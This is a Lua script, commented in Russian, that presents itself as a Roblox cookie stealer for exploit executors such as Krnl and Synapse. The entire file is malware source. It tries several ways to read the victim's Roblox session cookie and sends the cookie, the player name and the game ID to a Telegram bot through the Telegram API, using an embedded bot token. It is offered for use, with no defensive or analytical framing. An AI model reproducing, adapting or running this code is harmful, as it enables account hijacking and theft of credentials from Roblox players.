-- ==========================================
--  СТИЛЛЕР КУК ROBLOX (Telegram версия)
--  Для Xeno / Krnl / Synapse / ScriptWare
-- ==========================================

local telegramToken = "8803163183:AAHnPACkRGXejYGrg7J6BoziB_S2kDuTpOI"  -- ЗАМЕНИ
local chatID = "https://core.telegram.org/bots/api"           -- ЗАМЕНИ

local http = game:GetService("HttpService")
local player = game.Players.LocalPlayer

-- Отправка в Telegram
local function sendToTelegram(text)
    local url = string.format("https://api.telegram.org/bot%s/sendMessage", telegramToken)
    local payload = { chat_id = chatID, text = text, parse_mode = "Markdown" }
    local json = http:JSONEncode(payload)
    local headers = { ["Content-Type"] = "application/json" }
    local sent = false

    pcall(function()
        http:PostAsync(url, json, headers)
        sent = true
    end)

    if not sent and syn and syn.request then
        pcall(function()
            syn.request({ Url = url, Method = "POST", Headers = headers, Body = json })
            sent = true
        end)
    end

    if not sent and http.request then
        pcall(function()
            http.request({ Url = url, Method = "POST", Headers = headers, Body = json })
            sent = true
        end)
    end

    if not sent then
        warn("[СТИЛЛЕР] Не удалось отправить в Telegram! Скопируй вручную:")
        print(text)
    end
end

-- Получение куки
local function getCookie()
    local success, cookie = pcall(function()
        return http:GetCookie("https://www.roblox.com/")
    end)
    if success and cookie and cookie ~= "" then
        return cookie
    end

    if syn and syn.cookie then
        local c = syn.cookie
        if c and c ~= "" then
            return c
        end
    end

    local env = getrenv and getrenv() or _G
    if env and env.game and env.game:GetService then
        local envHttp = env.game:GetService("HttpService")
        if envHttp then
            local envCookie = envHttp:GetCookie("https://www.roblox.com/")
            if envCookie and envCookie ~= "" then
                return envCookie
            end
        end
    end

    return nil
end

-- Главная функция
local function main()
    print("[СТИЛЛЕР] Запущен. Жду куку...")

    local cookie = getCookie()
    if cookie then
        local msg = string.format(
            "*КУКА ROBLOX ПЕРЕХВАЧЕНА*\n```\n%s\n```\n*Игрок:* %s\n*ID места:* %s",
            cookie,
            player and player.Name or "Unknown",
            game.GameId or "N/A"
        )
        sendToTelegram(msg)
        print("[СТИЛЛЕР] Кука найдена и отправлена в Telegram!")
    else
        sendToTelegram("ОШИБКА: Кука не найдена. Игрок: " .. (player and player.Name or "Unknown"))
        print("[СТИЛЛЕР] Кука НЕ найдена.")
    end
end

main()
